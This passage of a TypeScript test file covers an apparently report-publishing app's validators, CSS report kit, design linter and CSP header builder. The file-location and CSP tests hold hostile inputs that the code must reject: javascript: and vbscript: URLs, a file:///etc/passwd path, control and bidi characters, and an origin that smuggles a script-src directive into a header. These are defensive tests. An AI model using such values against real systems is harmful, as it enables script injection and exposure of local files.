    expect(DocumentFieldValuesInputSchema.safeParse({ k: null }).success).toBe(false);

    // > 100 keys rejected
    const hundred: Record<string, string> = {};
    for (let i = 0; i < 100; i++) hundred[`k_${i}`] = 'ok';
    expect(DocumentFieldValuesInputSchema.safeParse(hundred).success).toBe(true);
    expect(
      DocumentFieldValuesInputSchema.safeParse({ ...hundred, k_100: 'too many' }).success,
    ).toBe(false);

    // Injected bridge includes field request/load/save hooks
    const normalized = normalizeVisualReportHtml(
      '<section><h1>Checklist</h1><input type="checkbox" data-field="done" /></section>',
      'Checklist',
    );
    expect(normalized).toContain('pharos:fields-request');
    expect(normalized).toContain('pharos:fields-values');
    expect(normalized).toContain('pharos:fields');
    expect(normalized).toContain('data-field');
  });

  it('validates Source Map file locations, Topic aliases, and Subproject roll-ups', () => {
    expect(inferFileLocationType('https://drive.google.com/file/d/abc', false)).toBe('cloud');
    expect(inferFileLocationType('https://example.com/spec', false)).toBe('web');
    expect(inferFileLocationType('box-01:/srv/data/export.csv', false)).toBe('remote');
    expect(inferFileLocationType('/tmp/contracts/lease.pdf', false)).toBe('local');
    expect(inferFileLocationType('C:/Users/demo/lease.pdf', false)).toBe('local');
    expect(inferFileLocationType('C:\\Users\\demo\\lease.pdf', false)).toBe('local');
    expect(inferFileLocationType(undefined, true)).toBe('attached');

    // URL scheme & bidi/control character validation across ALL locationTypes
    expect(validateFileLocation('web', 'https://example.com/doc').ok).toBe(true);
    expect(validateFileLocation('cloud', 'https://drive.google.com/file/d/1').ok).toBe(true);
    expect(validateFileLocation('local', '/tmp/contracts/lease.pdf').ok).toBe(true);
    expect(validateFileLocation('local', 'C:/Users/demo/lease.pdf').ok).toBe(true);
    expect(validateFileLocation('remote', 'box-01:/srv/data/file.csv').ok).toBe(true);
    expect(validateFileLocation('remote', 's3://bucket/key.pdf').ok).toBe(true);

    expect(validateFileLocation('web', 'javascript:alert(1)').ok).toBe(false);
    expect(validateFileLocation('cloud', 'file:///etc/passwd').ok).toBe(false);
    expect(validateFileLocation('local', 'javascript:alert(1)').ok).toBe(false);
    expect(validateFileLocation('local', 'file:///etc/passwd').ok).toBe(false);
    expect(validateFileLocation('local', 'data:text/html,hi').ok).toBe(false);
    expect(validateFileLocation('remote', 'javascript://%0aalert(1)').ok).toBe(false);
    expect(validateFileLocation('remote', 'file:///etc/passwd').ok).toBe(false);
    expect(validateFileLocation('remote', 'ftp://example.com/a').ok).toBe(false);
    expect(validateFileLocation('remote', 'http:/x').ok).toBe(false);
    expect(validateFileLocation('remote', 'https:/example.com/a').ok).toBe(false);
    expect(validateFileLocation('remote', 'ftp:/files/a.zip').ok).toBe(false);
    expect(validateFileLocation('remote', 'mailto:/team@example.com').ok).toBe(false);
    expect(validateFileLocation('remote', 'ssh:/missing-double-slash').ok).toBe(false);
    expect(inferFileLocationType('http:/x', false)).not.toBe('remote');
    expect(inferFileLocationType('https:/example.com/a', false)).not.toBe('remote');
    expect(inferFileLocationType('ftp:/files/a.zip', false)).not.toBe('remote');
    expect(validateFileLocation('attached', 'vbscript:msgbox(1)').ok).toBe(false);
    expect(validateFileLocation('local', '/tmp/a\0b').ok).toBe(false);
    expect(validateFileLocation('local', '/tmp/a\u202eb').ok).toBe(false);
    expect(validateFileLocation('remote', '').ok).toBe(false);

    // AttachedFileSchema trims stored location strings
    const parsedFile = AttachedFileSchema.parse({
      id: 'f_trim',
      projectId: 'p1',
      name: 'Spec.pdf',
      folder: 'Specs',
      fileType: 'pdf',
      sizeLabel: '—',
      locationType: 'web',
      location: '  https://example.com/spec  ',
      certainty: 'confirmed',
      updatedAt: '2026-12-08',
      summary: 'Trimmed URL',
    });
    expect(parsedFile.location).toBe('https://example.com/spec');

    // PublishDocument accepts topic alias without folder
    expect(
      PublishDocumentInputSchema.safeParse({
        projectId: 'p1',
        topic: 'Reviews',
        title: 'Brief',
        summary: 'S',
        takeaway: 'Takeaway sentence here',
        html: '<svg></svg>',
      }).success,
    ).toBe(true);
    expect(
      PublishDocumentInputSchema.safeParse({
        projectId: 'p1',
        title: 'Missing Topic',
        summary: 'S',
        takeaway: 'Takeaway sentence here',
        html: '<svg></svg>',
      }).success,
    ).toBe(false);

    // Topic helper matches Folder helper
    expect(computeProjectTopics).toBe(computeProjectFolders);

    // Subproject roll-up calculation
    expect(computeSubprojectRollup([])).toBeNull();
    const rollup = computeSubprojectRollup([
      {
        id: 'p_a',
        name: 'Track A',
        status: 'attention',
        progressPercent: 40,
        openDecisions: 1,
        openRequests: 2,
        nextDeadline: { title: 'Cutoff A', dueDate: '2026-12-16', daysUntil: 8 },
      },
      {
        id: 'p_b',
        name: 'Track B',
        status: 'completed',
        progressPercent: 100,
        openDecisions: 0,
        openRequests: 1,
        nextDeadline: { title: 'Cutoff B', dueDate: '2026-12-12', daysUntil: 4 },
      },
    ]);
    expect(rollup).toEqual({
      subprojectCount: 2,
      activeCount: 1,
      completedCount: 1,
      attentionCount: 1,
      averageProgressPercent: 70,
      openDecisions: 1,
      openRequests: 3,
      nearestDeadline: {
        projectId: 'p_b',
        projectName: 'Track B',
        title: 'Cutoff B',
        dueDate: '2026-12-12',
        daysUntil: 4,
      },
    });
  });

  it('injects the opt-in zero-specificity Editorial Base Kit before report styles and fixes table wrapping in frame styles', () => {
    const html =
      '<!doctype html><html><head><style>body{background:#fff}h1{color:#123456}</style></head><body><main class="page pharos-editorial"><h1>Brief</h1></main></body></html>';
    const framed = withPharosFrameStyle(html);

    const editorialIdx = framed.indexOf('data-pharos-editorial="1"');
    const reportStyleIdx = framed.indexOf('#123456');
    const frameIdx = framed.indexOf('data-pharos-frame="1"');
    const headCloseIdx = framed.indexOf('</head>');

    expect(editorialIdx).toBeGreaterThan(-1);
    expect(editorialIdx).toBeLessThan(reportStyleIdx);
    expect(frameIdx).toBeGreaterThan(reportStyleIdx);
    expect(frameIdx).toBeLessThan(headCloseIdx);

    // Editorial Base Kit is strictly scoped to .pharos-editorial (never alters legacy reports)
    expect(PHAROS_EDITORIAL_BASE).toContain(':where(.pharos-editorial)');
    expect(PHAROS_EDITORIAL_BASE).toContain(':where(html.dark .pharos-editorial)');
    expect(PHAROS_EDITORIAL_BASE).toContain(':where(.pharos-editorial .kpis)');
    expect(PHAROS_EDITORIAL_BASE).toContain(':where(.pharos-editorial aside.side)');
    expect(PHAROS_EDITORIAL_BASE).not.toContain(':where(h1)');
    expect(PHAROS_EDITORIAL_BASE).not.toContain('text-transform:uppercase');
    expect(PHAROS_EDITORIAL_BASE).not.toContain(':where(*,*::before');
    expect(PHAROS_EDITORIAL_BASE).toContain(
      ':where(.pharos-editorial) *::before,:where(.pharos-editorial) *::after{box-sizing:border-box}',
    );
    // Uses explicit font-* properties (not shorthand font:) on headings so partial overrides stay intact
    expect(PHAROS_EDITORIAL_BASE).toContain(
      ':where(.pharos-editorial h1){margin:0 0 12px;font-family:var(--sans);font-weight:700;',
    );
    // A Base Kit report starts on the app's own left edge (the top bar's and the connected
    // strip's), with or without the section list beside it: no browser body margin, no centring,
    // no side padding. Zero specificity, and only for bodies that hold a Base Kit report.
    expect(PHAROS_EDITORIAL_BASE).toContain(
      ':where(body.pharos-editorial,body:has(.pharos-editorial)){margin:0}',
    );
    expect(PHAROS_EDITORIAL_BASE).toContain(
      ':where(.pharos-editorial.page,.pharos-editorial .page){max-width:960px;margin:0;padding:8px 0 48px}',
    );
    expect(PHAROS_EDITORIAL_BASE).not.toContain('margin:0 auto');
    expect(PHAROS_EDITORIAL_BASE).not.toMatch(/(^|[;{])body\s*\{/m);

    // Both dark-aware and light-only frame styles keep whole words (break-word) while allowing
    // links and inline code/IDs inside table cells to break cleanly (anywhere).
    for (const frameStyle of [PHAROS_FRAME_STYLE, PHAROS_FRAME_STYLE_LIGHT_ONLY]) {
      expect(frameStyle).toContain('body{overflow-wrap:break-word}');
      expect(frameStyle).toContain(
        'p,li,td,th,dd,dt,h1,h2,h3,h4,figcaption,blockquote{overflow-wrap:break-word}',
      );
      expect(frameStyle).toContain(
        'td :is(a,code,kbd,samp),th :is(a,code,kbd,samp){overflow-wrap:anywhere}',
      );
      expect(frameStyle).toContain('pre,code{white-space:pre-wrap;overflow-wrap:anywhere}');
    }

    // Opt-in .pharos-editorial report without custom dark CSS is dark-aware (gets transparent canvas),
    // while a light-only report without .pharos-editorial still keeps its light fallback in dark mode.
    expect(framed).toContain('background:transparent!important');
    const lightOnly = withPharosFrameStyle(
      '<!doctype html><html><head><style>body{color:#111}</style></head><body><p>Light only</p></body></html>',
    );
    expect(lightOnly).toContain('data-pharos-editorial="1"');
    expect(lightOnly).toContain('html.dark,html.dark body{background-color:#ffffff}');
    expect(lightOnly).not.toContain('background:transparent!important');

    // Idempotent on full documents, preserves doctype on head-less docs, and works on fragments
    expect(withPharosFrameStyle(framed)).toBe(framed);
    const doctypeNoHead = withPharosFrameStyle('<!doctype html><body><p>Hello</p></body>');
    expect(doctypeNoHead.startsWith('<!doctype html>')).toBe(true);
    expect(doctypeNoHead).toContain('data-pharos-editorial="1"');
    expect(doctypeNoHead).toContain('data-pharos-frame="1"');
    const fragmentFramed = withPharosFrameStyle('<style>body{background:#fff}</style><p>x</p>');
    expect(fragmentFramed.indexOf('data-pharos-editorial="1"')).toBeLessThan(
      fragmentFramed.indexOf('#fff'),
    );
    expect(fragmentFramed.indexOf('data-pharos-frame="1"')).toBeGreaterThan(
      fragmentFramed.indexOf('#fff'),
    );
    expect(withPharosFrameStyle(fragmentFramed)).toBe(fragmentFramed);
  });

  it('builds the report kit in the Swiss look: one sans face, three weights, square corners, readable in light and dark', () => {
    const kit = PHAROS_EDITORIAL_BASE;
    // One sans face; no serif face anywhere (--serif stays defined for older reports but gives the sans face)
    expect(kit).not.toMatch(/Georgia|Palatino|Iowan|Times/);
    expect(kit).toMatch(/--serif:"Helvetica Neue",Helvetica,Inter,[^;]*sans-serif;/);
    // Weights 400/600/700 only
    const weights = new Set([...kit.matchAll(/font-weight:(\d+)/g)].map((m) => m[1]));
    expect([...weights].sort()).toEqual(['400', '600', '700']);
    // Corners 0-2 px (status squares too), no spaced capitals
    for (const m of kit.matchAll(/border-radius:([^;}]+)/g)) {
      expect(['0', '2px']).toContain(m[1]);
    }
    expect(kit).not.toMatch(/text-transform/);
    for (const m of kit.matchAll(/letter-spacing:([^;}]+)/g)) {
      expect(parseFloat(m[1]!)).toBeLessThanOrEqual(0);
    }
    // Calm number strip: columns with thin rules between them, numbers bold and tabular, no card box
    expect(kit).toContain(
      ':where(.pharos-editorial .kpi){min-width:0;padding:12px 16px 14px;border-left:1px solid var(--rule)}',
    );
    expect(kit).toMatch(
      /\.kpi \.val\)\{[^}]*font-weight:700;[^}]*font-variant-numeric:tabular-nums/,
    );
    expect(kit).not.toMatch(/\.kpis?\)\{[^}]*(?:background|box-shadow|border-radius)/);
    // Every variable name older reports use is still defined, in light and in dark
    const light = /:where\(\.pharos-editorial\)\{([^}]*)\}/.exec(kit)![1]!;
    const dark = /:where\(html\.dark \.pharos-editorial\)\{([^}]*)\}/.exec(kit)![1]!;
    for (const name of [
      'ink',
      'mute',
      'faint',
      'rule',
      'rule-strong',
      'tint',
      'accent',
      'accent-soft',
      'slip',
      'slip-soft',
      'ok',
      'sans',
      'serif',
      'mono',
    ]) {
      expect(light).toContain(`--${name}:`);
    }
    for (const name of [
      'ink',
      'mute',
      'faint',
      'rule',
      'rule-strong',
      'tint',
      'accent',
      'accent-soft',
      'slip',
      'slip-soft',
      'ok',
    ]) {
      expect(dark).toContain(`--${name}:`);
    }
    // Text colours stay readable (4.5:1) on the page behind the report in each mode
    const token = (block: string, name: string) =>
      new RegExp(`--${name}:(#[0-9a-f]{6})`).exec(block)![1]!;
    const lum = (hex: string) => {
      const [r, g, b] = [1, 3, 5]
        .map((i) => parseInt(hex.slice(i, i + 2), 16) / 255)
        .map((v) => (v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4));
      return 0.2126 * r! + 0.7152 * g! + 0.0722 * b!;
    };
    const ratio = (a: string, b: string) => {
      const [x, y] = [lum(a), lum(b)].sort((p, q) => q - p);
      return (x! + 0.05) / (y! + 0.05);
    };
    for (const name of ['ink', 'mute', 'faint', 'accent', 'slip', 'danger']) {
      expect(ratio(token(light, name), '#ffffff'), `light ${name}`).toBeGreaterThanOrEqual(4.5);
      for (const bg of ['#0a0a0a', '#111111']) {
        expect(ratio(token(dark, name), bg), `dark ${name} on ${bg}`).toBeGreaterThanOrEqual(4.5);
      }
    }
    // The light-only frame rule (a white page under reports written for light only) is kept
    expect(PHAROS_FRAME_STYLE_LIGHT_ONLY).toContain(
      'html.dark,html.dark body{background-color:#ffffff}',
    );
    // A report built only on the kit lints clean (the kit's own rules never trip the Swiss notes)
    const kitAsOwnStyle = kit.replace('data-pharos-editorial="1"', '');
    const kitOnly = lintVisualReportHtml(
      `<!doctype html><html><head>${kitAsOwnStyle}</head><body><main class="page pharos-editorial"><h1>Every check passed</h1><div class="kpis"><div class="kpi"><div class="val">12</div><div class="lab">Checks</div></div></div></main></body></html>`,
    );
    expect(kitOnly.warnings).toEqual([]);
  });

  it('notes spaced capitals, rounded boxes above 4 px and more than 2 accent colours, and stays quiet on clean Swiss reports', () => {
    const wrap = (style: string, body = '') =>
      `<!doctype html><html><head><style>${style}</style></head><body><main class="page pharos-editorial"><h1>Every check passed this week</h1><div class="kpis"><div class="kpi"><div class="val">12</div></div></div>${body}</main></body></html>`;
    const notes = (html: string) => lintVisualReportHtml(html).warnings;
    const has = (html: string, re: RegExp) => notes(html).some((w) => re.test(w));
    const CAPS = /Small capitals with wide letter spacing/;
    const ROUND = /Rounded corners above 4 px/;
    const ACCENTS = /accent colours found/;

    // Spaced capitals: in a style rule (em and px), inline, and as letter-spaced capitals in a chart label
    expect(has(wrap('.label{text-transform:uppercase;letter-spacing:.08em}'), CAPS)).toBe(true);
    expect(has(wrap('th{letter-spacing:2px;text-transform:uppercase}'), CAPS)).toBe(true);
    expect(
      has(
        wrap('', '<span style="text-transform:uppercase;letter-spacing:0.1em">Status</span>'),
        CAPS,
      ),
    ).toBe(true);
    expect(
      has(
        wrap(
          '',
          '<svg viewBox="0 0 10 10"><text letter-spacing="1.5">ISOLATED SANDBOX</text></svg>',
        ),
        CAPS,
      ),
    ).toBe(true);

    // A class that spaces letters wide, on a label typed in capitals
    expect(
      has(wrap('.eyebrow-tag{letter-spacing:0.12em}', '<p class="eyebrow-tag">LAYER 3</p>'), CAPS),
    ).toBe(true);
    expect(has(wrap('.wide{letter-spacing:0.12em}', '<p class="wide">Layer three</p>'), CAPS)).toBe(
      false,
    );

    // Rounded boxes: px, rem, one corner, inline, and SVG rectangles
    expect(has(wrap('.box{border:1px solid #ddd;border-radius:8px}'), ROUND)).toBe(true);
    expect(has(wrap('.box{border-radius:0.5rem}'), ROUND)).toBe(true);
    expect(has(wrap('.box{border-top-left-radius:12px}'), ROUND)).toBe(true);
    expect(has(wrap('', '<div style="border-radius:10px">x</div>'), ROUND)).toBe(true);
    expect(
      has(wrap('', '<svg viewBox="0 0 10 10"><rect rx="6" width="5" height="5"/></svg>'), ROUND),
    ).toBe(true);

    // More than 2 accent colours (blue, green, purple), in styles or chart fills
    expect(
      notes(wrap(':root{--a:#0047ff;--b:#16a34a;--c:#9333ea}')).some((w) =>
        /^3 accent colours found/.test(w),
      ),
    ).toBe(true);
    expect(
      has(
        wrap(
          '',
          '<svg viewBox="0 0 10 10"><rect fill="#0047ff"/><rect fill="#0d9488"/><rect fill="#db2777"/></svg>',
        ),
        ACCENTS,
      ),
    ).toBe(true);

    // Notes, not rejections: a report with all three still passes validation
    const allThree = wrap(
      '.l{text-transform:uppercase;letter-spacing:.1em}.b{border-radius:12px}:root{--a:#0047ff;--b:#16a34a;--c:#9333ea}',
    );
    expect(validateVisualReportHtml(allThree)).toEqual({ ok: true });
    expect(
      notes(allThree).filter((w) => CAPS.test(w) || ROUND.test(w) || ACCENTS.test(w)),
    ).toHaveLength(3);

    // Quiet on clean Swiss HTML: one accent in light and its dark shade, orange and red for status,
    // greys, 0-2 px corners, round status dots, rx up to 4, negative tracking on headings, and
    // small capitals without wide spacing
    const clean = wrap(
      [
        ':root{--accent:#0047ff;--warn:#b54700;--danger:#c4161c;--ink:#111111;--rule:#e5e5e5}',
        'html.dark{--accent:#6b9bff;--warn:#ff9640;--danger:#ff7070;--ink:#ededed}',
        '@media (prefers-color-scheme: dark){:root{--accent:#6b9bff}}',
        'h1{letter-spacing:-0.02em}',
        '.tag{text-transform:uppercase;letter-spacing:0.04em}',
        'button{border-radius:2px}.dot{border-radius:50%}.chip{border-radius:4px}',
      ].join('\n'),
      '<svg viewBox="0 0 10 10"><rect rx="2" fill="#0047ff" width="4" height="4"/><rect rx="4" fill="#b54700" width="4" height="4"/><rect fill="#c4161c" width="4" height="4"/><rect fill="#cccccc" width="4" height="4"/><text letter-spacing="0.5">Q4</text></svg>',
    );
    expect(notes(clean).filter((w) => CAPS.test(w) || ROUND.test(w) || ACCENTS.test(w))).toEqual(
      [],
    );
    // Two accents (blue and green) are still allowed
    expect(has(wrap(':root{--a:#0047ff;--b:#16a34a}'), ACCENTS)).toBe(false);

    // Plain words, no code terms, like every other note
    const CODE_TERMS = /<|>|=|data-|pharos\.|KPI|svg|takeaway/i;
    for (const w of notes(allThree)) expect(w).not.toMatch(CODE_TERMS);
  });

  it('flags AI-slop templates in plain language, stays linear on pathological input, and avoids false positives', () => {
    const slopHtml = `<!doctype html>
    <html>
      <head>
        <style>
          [data-theme="dark"] { --ink: #fff; }
          :root { --bar-1:#2563eb; --bar-2:#16a34a; --bar-3:#f59e0b; --bar-4:#dc2626; --bar-5:#9333ea; }
          .callout { border-left-width: 4px; border-left-style: solid; border-radius: 0.5rem; padding: 12px; }
        </style>
      </head>
      <body>
        <div class="eyebrow">QUARTERLY OPERATIONS BRIEF</div>
        <h1>Warehouse audit complete (48/48 checks pass)</h1>
        <div class="kpis">
          <div class="kpi"><div class="val">48 / 48</div><div class="lab">Checks pass</div></div>
        </div>
        <section data-section="1">
          <span data-explain="A long multi-word explanation stuffed directly into the short term attribute instead of data-tip">Bonded storage</span>
          <div class="card">A</div><div class="card">B</div><div class="card">C</div>
          <div class="card">D</div><div class="card">E</div><div class="card">F</div>
          <span class="pill">OK</span><span class="pill">OK</span><span class="pill">OK</span>
          <span class="pill">OK</span><span class="pill">OK</span><span class="pill">OK</span>
          <div class="step-num">1</div><div class="step-num">2</div>
          <svg viewBox="0 0 100 40">
            <rect fill="#2563eb" width="10" height="10"/>
            <rect fill="#16a34a" width="10" height="10"/>
            <rect fill="#f59e0b" width="10" height="10"/>
            <rect fill="#dc2626" width="10" height="10"/>
            <rect fill="#9333ea" width="10" height="10"/>
          </svg>
          <p>${'narrative '.repeat(190)}</p>
        </section>
      </body>
    </html>`;

    const slopLint = lintVisualReportHtml(slopHtml, {
      takeaway: 'Warehouse audit finished with zero open findings.',
    });
    expect(slopLint.warnings.some((w) => /dark class/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /bare numbers/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /term name/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /boxed cards/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /left-stripe/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /eyebrow/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /rounded status pills/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /Too many chart colors/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /step-circle/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /48\/48/.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /Long unbroken paragraph/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /Rounded corners above 4 px/i.test(w))).toBe(true);
    expect(slopLint.warnings.some((w) => /^3 accent colours/i.test(w))).toBe(true);
    expect(slopLint.warnings).toHaveLength(13);

    // Every new warning uses plain language without code terms so owners can read them verbatim
    const CODE_TERMS = /<|>|=|data-|pharos\.|KPI|svg|takeaway/i;
    for (const warning of slopLint.warnings) {
      expect(warning, `warning contained code terms: ${warning}`).not.toMatch(CODE_TERMS);
    }

    // Clean Swiss report (including collapsible <details>, 40-item list, a direct-labeled diagram in one
    // accent, orange, red and greys,
    // and consecutive unclosed <p> tags under 180 words each) gets 0 warnings
    const fortyListItems = Array.from(
      { length: 40 },
      (_, i) => `<li>Aisle ${i + 1} fire extinguisher inspection verified on schedule.</li>`,
    ).join('');
    const cleanEditorial = withPharosFrameStyle(`<!doctype html>
    <html>
      <head>
        <style>
          html.dark { --accent: #7aa7e8; }
          aside.side { border-left: 1px solid var(--rule); }
        </style>
      </head>
      <body>
        <main class="page pharos-editorial">
          <h1>Warehouse audit cleared every safety check before peak shipping</h1>
          <div class="kpis">
            <div class="kpi"><div class="val">48 / 48</div><div class="lab">Checks pass</div></div>
          </div>
          <section class="sec" data-section="Safety checks by aisle">
            <div class="sec-grid">
              <div class="main">
                <p>All aisles meet <span data-explain="Bonded storage" data-tip="Customs-approved storage before import duty is due.">bonded storage</span> standards.
                <p>${'shortnote '.repeat(60)}
                <p>${'shortnote '.repeat(60)}
                <p>${'shortnote '.repeat(60)}
                <p>${'shortnote '.repeat(60)}
                <svg viewBox="0 0 100 40">
                  <rect fill="#2563eb" width="10" height="10"/>
                  <rect fill="#555555" width="10" height="10"/>
                  <rect fill="#f59e0b" width="10" height="10"/>
                  <rect fill="#dc2626" width="10" height="10"/>
                  <rect fill="#999999" width="10" height="10"/>
                </svg>
                <ul>${fortyListItems}</ul>
                <details><summary>Full checklist notes</summary><p>${'appendix '.repeat(220)}</p></details>
                <button type="button" data-file-id="f_audit">Audit-Q4.pdf</button>
              </div>
              <aside class="side">Verified against Q4 inspection sheets.</aside>
            </div>
          </section>
        </main>
      </body>
    </html>`);

    const cleanLint = lintVisualReportHtml(cleanEditorial, {
      takeaway: 'Every warehouse safety check passed ahead of peak shipping.',
      sourceFileIds: ['f_audit'],
    });
    expect(cleanLint.warnings).toEqual([]);

    // Left-stripe callouts with right-only, sub-0.1, or CSS variable border-radius are caught
    for (const radius of ['0 8px 8px 0', '0.05rem', 'var(--r)']) {
      const sample = `<html><head><style>.note{border-left:4px solid #1d4e89;border-radius:${radius}}</style></head><body><div class="kpi">1</div><div class="note">Watch out</div></body></html>`;
      expect(lintVisualReportHtml(sample).warnings.some((w) => /left-stripe/i.test(w))).toBe(true);
    }

    // Pathological adversarial inputs (20,000 unclosed .kpi / <svg>, including <details> & dark mode)
    // stay strictly linear and fast across Node 22/24/26
    const unclosedKpis = `<body><h1>Audit 12/12</h1>${'<div class="kpi">x'.repeat(20_000)}</body>`;
    const unclosedKpisWithDetails = `<body><h1>Audit 12/12</h1>${'<div class="kpi">x'.repeat(20_000)}<details><p>appendix</p></details></body>`;
    const unclosedSvgs = `<body><div class="kpi">ok</div>${'<svg>'.repeat(20_000)}</body>`;
    const unclosedDarkSvgs = `<body class="pharos-editorial"><div class="kpi">ok</div>${'<svg>'.repeat(20_000)}</body>`;
    const start = Date.now();
    lintVisualReportHtml(unclosedKpis);
    lintVisualReportHtml(unclosedKpisWithDetails);
    lintVisualReportHtml(unclosedSvgs);
    lintVisualReportHtml(unclosedDarkSvgs);
    expect(Date.now() - start).toBeLessThan(1500);

    // Unicode case-expansion safety: Turkish dotted capital İ (U+0130) before <details> must not shift offsets
    const turkishDetails = `<!doctype html><html lang="en"><body><main class="page pharos-editorial">
      <h1>İstanbul warehouse safety cleared before peak shipping</h1>
      <div class="kpis"><div class="kpi"><div class="val">48 / 48</div><div class="lab">Checks pass</div></div></div>
      <p>İstanbul corridor summary stays concise.</p>
      <details><summary>Appendix</summary><p>${'appendix '.repeat(220)}</p></details>
    </main></body></html>`;
    expect(lintVisualReportHtml(turkishDetails).warnings).toEqual([]);

    // Raw internal Pharos IDs in visible text/takeaway trigger a warning, while attributes stay clean
    const withRawIds = `<!doctype html><html lang="en"><body><main class="page pharos-editorial">
      <h1>Check itm_gap_18 and file_clip_1</h1>
      <div class="kpis"><div class="kpi"><div class="val">1</div><div class="lab">Open</div></div></div>
      <p>See doc_audit_1 for notes.</p>
    </main></body></html>`;
    expect(lintVisualReportHtml(withRawIds).warnings.some((w) => /Internal Pharos IDs/i.test(w))).toBe(true);

    const cleanHumanTitles = `<!doctype html><html lang="en"><body><main class="page pharos-editorial">
      <h1>Audit clip verified and ready for review</h1>
      <div class="kpis"><div class="kpi"><div class="val">1</div><div class="lab">Ready</div></div></div>
      <p>Open <button type="button" data-file-id="file_clip_1">Demo Clip (MP4)</button> linked to
      <span data-item-id="itm_gap_18">Daily Use Gate</span>.</p>
    </main></body></html>`;
    expect(
      lintVisualReportHtml(cleanHumanTitles, {
        takeaway: 'Demo Clip (MP4) passed verification for Daily Use Gate.',
        sourceFileIds: ['file_clip_1'],
      }).warnings,
    ).toEqual([]);
  });

  it('validates sidebar project CRUD, reorder, and section rename contracts', () => {
    expect(
      CreateProjectInputSchema.parse({ name: '  Kitchen Remodel  ', sectionName: '  Home  ' }),
    ).toEqual({
      name: 'Kitchen Remodel',
      sectionName: 'Home',
    });
    expect(CreateProjectInputSchema.parse({ name: 'Solo', sectionName: '   ' }).sectionName).toBe(
      null,
    );
    expect(CreateProjectInputSchema.safeParse({ name: '   ' }).success).toBe(false);

    expect(UpdateProjectInputSchema.safeParse({}).success).toBe(false);
    expect(
      UpdateProjectInputSchema.parse({ pinned: true, archived: false, sectionName: '  ' }),
    ).toEqual({
      pinned: true,
      archived: false,
      sectionName: null,
    });

    expect(
      ReorderSidebarInputSchema.safeParse({
        updates: [{ projectId: 'prj_a', sortOrder: 0, sectionName: 'Work', pinned: true }],
      }).success,
    ).toBe(true);
    expect(ReorderSidebarInputSchema.safeParse({ updates: [] }).success).toBe(false);

    expect(RenameSectionInputSchema.safeParse({ from: 'Work', to: 'Client Work' }).success).toBe(
      true,
    );
    expect(RenameSectionInputSchema.safeParse({ from: 'Work', to: '  Work  ' }).success).toBe(
      false,
    );
  });

  it('builds strict report CSP headers and rejects malformed or injected origins', () => {
    expect(buildReportCspHeader()).toBe(REPORT_CSP_HEADER);
    expect(buildReportCspHeader([])).toBe(REPORT_CSP_HEADER);
    expect(REPORT_CSP_HEADER).toContain("sandbox allow-scripts; form-action 'none';");
    expect(REPORT_CSP_META).toContain("form-action 'none';");
    const withAncestors = buildReportCspHeader([
      'https://app.example.com/',
      'http://192.168.10.20:8080',
      'https://[::1]:8443',
      'https://app.example.com',
    ]);
    expect(withAncestors).toContain("sandbox allow-scripts; form-action 'none';");
    expect(withAncestors).toContain(
      "frame-ancestors 'self' http://localhost:* http://127.0.0.1:* https://app.example.com http://192.168.10.20:8080 https://[::1]:8443;",
    );

    expect(() => buildReportCspHeader(['https://*.example.com'])).toThrow(/Invalid report/);
    expect(() => buildReportCspHeader(['https://app.example.com/path'])).toThrow(/Invalid report/);
    expect(() =>
      buildReportCspHeader(["https://app.example.com; script-src 'unsafe-eval'"]),
    ).toThrow(/Invalid report/);
    expect(() => buildReportCspHeader(['javascript:alert(1)'])).toThrow(/Invalid report/);
    expect(() => buildReportCspHeader(['https://app.example.com:99999'])).toThrow(/Invalid port/);
  });

  it('extracts report HTML references while ignoring scripts, styles, and comments', () => {
    const html = `
      <!-- <button data-file-id="file_commented" data-item-id="itm_commented">ignored</button> -->
      <style>.x { content: "data-file-id='file_style'"; }</style>
      <main class="page pharos-editorial">
        <p>Example in prose: data-item-id="itm_prose" and data-file-id="file_prose"</p>
        <pre><code>&lt;button data-item-id="itm_code" data-file-id="file_code"&gt;&lt;/button&gt;</code></pre>
        <code><button data-item-id="itm_inline_code">x</button></code>
        <template><button data-item-id="itm_tpl">t</button></template>
        <button data-file-id="file_a">Doc A</button>
        <button data-file-id='file_b'>Doc B</button>
        <button data-file-id="file_a">Duplicate A</button>
        <button data-item-id="itm_1">Task 1</button>
        <button data-item-id='itm_2'>Task 2</button>
      </main>
      <script>const tpl = '<button data-file-id="file_js" data-item-id="itm_js"></button>';</script>
    `;
    expect(extractReportReferences(html)).toEqual({
      fileIds: ['file_a', 'file_b'],
      itemIds: ['itm_1', 'itm_2'],
    });
  });

  it('computes unified bidirectional connections across tasks, reports, decisions, and files', () => {
    const stage1 = {
      id: 'stg_1',
      projectId: 'prj_1',
      title: 'Phase 1',
      order: 0,
      status: 'active' as const,
      summary: 'Active phase',
    };
    const stage2 = {
      id: 'stg_2',
      projectId: 'prj_1',
      title: 'Phase 2',
      order: 1,
      status: 'upcoming' as const,
      summary: 'Next phase',
    };
    const item1 = {
      id: 'itm_1',
      projectId: 'prj_1',
      stageId: 'stg_1',
      title: 'Upstream',
      kind: 'action' as const,
      status: 'done' as const,
      summary: 'Done',
      outcomes: [],
      dependsOnItemIds: [],
      relatedDocumentIds: ['doc_1'],
      evidenceFileIds: ['file_1'],
      updatedAt: '2026-12-09',
    };
    const item2 = {
      id: 'itm_2',
      projectId: 'prj_1',
      stageId: 'stg_1',
      title: 'Current Task',
      kind: 'action' as const,
      status: 'in_progress' as const,
      summary: 'Working',
      outcomes: [],
      dependsOnItemIds: ['itm_1'],
      relatedDocumentIds: ['doc_1'],
      evidenceFileIds: ['file_2'],
      updatedAt: '2026-12-09',
    };
    const itemArchived = {
      id: 'itm_arch',
      projectId: 'prj_1',
      stageId: 'stg_2',
      title: 'Archived Task',
      kind: 'action' as const,
      status: 'open' as const,
      summary: 'Old',
      outcomes: [],
      dependsOnItemIds: ['itm_2'],
      relatedDocumentIds: ['doc_1'],
      evidenceFileIds: ['file_1'],
      archivedAt: '2026-12-08T00:00:00.000Z',
